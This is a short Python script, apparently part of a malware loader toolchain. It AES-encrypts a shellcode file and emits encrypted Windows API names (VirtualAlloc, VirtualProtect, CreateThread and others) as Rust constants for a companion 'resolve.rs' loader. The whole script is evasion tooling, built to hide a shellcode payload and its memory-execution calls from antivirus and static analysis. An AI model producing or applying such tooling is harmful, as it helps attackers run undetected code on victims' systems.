#!/usr/bin/env python3
import argparse
import os
import sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("payload")
    ap.add_argument("--key", required=True)
    ap.add_argument("--iv", required=True)
    args = ap.parse_args()

    with open(args.payload, "rb") as f:
        raw = f.read()
    print(f"[+] Loaded {len(raw)} bytes of shellcode")

    key = bytes.fromhex(args.key)
    iv = bytes.fromhex(args.iv)

    # Chiffrement AES-256 uniquement (pas de XOR)
    padded = pad(raw, AES.block_size)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    enc = cipher.encrypt(padded)

    out = os.path.splitext(args.payload)[0] + ".enc"
    with open(out, "wb") as f:
        f.write(enc)
    print(f"[+] Wrote encrypted payload -> {out} ({len(enc)} bytes)")

    print("\n// --- AES-256 Encrypted API Names for resolve.rs ---")
    api_names = ["VirtualAlloc", "VirtualProtect", "CreateThread", "WaitForSingleObject", "CloseHandle", "GetLastError"]

    for name in api_names:
        data = name.encode() + b'\0'
        padded = pad(data, AES.block_size)
        cipher = AES.new(key, AES.MODE_CBC, iv)
        enc = cipher.encrypt(padded)
        
        ident = "ENC_" + name.upper()
        body = ", ".join(f"0x{b:02X}" for b in enc)
        print(f"const {ident}: &[u8] = &[{body}];")

if __name__ == "__main__":
    main()